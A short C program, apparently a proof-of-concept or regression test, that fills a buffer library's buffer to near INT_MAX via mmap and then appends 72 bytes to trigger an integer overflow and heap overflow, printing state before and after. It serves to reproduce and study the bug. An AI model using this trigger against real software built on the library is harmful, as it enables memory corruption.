#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <limits.h>
#include <sys/mman.h>
#include "buffer.h"

int main(void) {
    struct buffer *b = buffer_create();
    if (!b) {
        fprintf(stderr, "buffer_create failed\n");
        return 2;
    }

    int target_final_sz = INT_MAX - 3;
    int first_fill = target_final_sz - BUFFER_SIZE_MIN;
    char *src = mmap(NULL, (size_t)first_fill, PROT_READ, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (src == MAP_FAILED) {
        perror("mmap");
        buffer_free(b);
        return 2;
    }

    if (!buffer_append(b, src, first_fill)) {
        fprintf(stderr, "first buffer_append(%d) failed\n", first_fill);
        munmap(src, (size_t)first_fill);
        buffer_free(b);
        return 2;
    }

    int pad_inside = target_final_sz - 56 - b->data_count;
    if (!buffer_append(b, src, pad_inside)) {
        fprintf(stderr, "pad buffer_append(%d) failed\n", pad_inside);
        munmap(src, (size_t)first_fill);
        buffer_free(b);
        return 2;
    }

    printf("PRE_OVERFLOW: buffer_size=%d data_offset=%d data_count=%d free_bytes=%d next_size=72\n",
           b->buffer_size, b->data_offset, b->data_count,
           b->buffer_size - b->data_offset - b->data_count);
    fflush(stdout);

    char hdr72[72];
    memset(hdr72, 'B', sizeof(hdr72));
    int ret = buffer_append(b, hdr72, 72);
    printf("POST_OVERFLOW: ret=%d buffer_size=%d data_count=%d\n",
           ret, b->buffer_size, b->data_count);

    munmap(src, (size_t)first_fill);
    buffer_free(b);
    return 0;
}
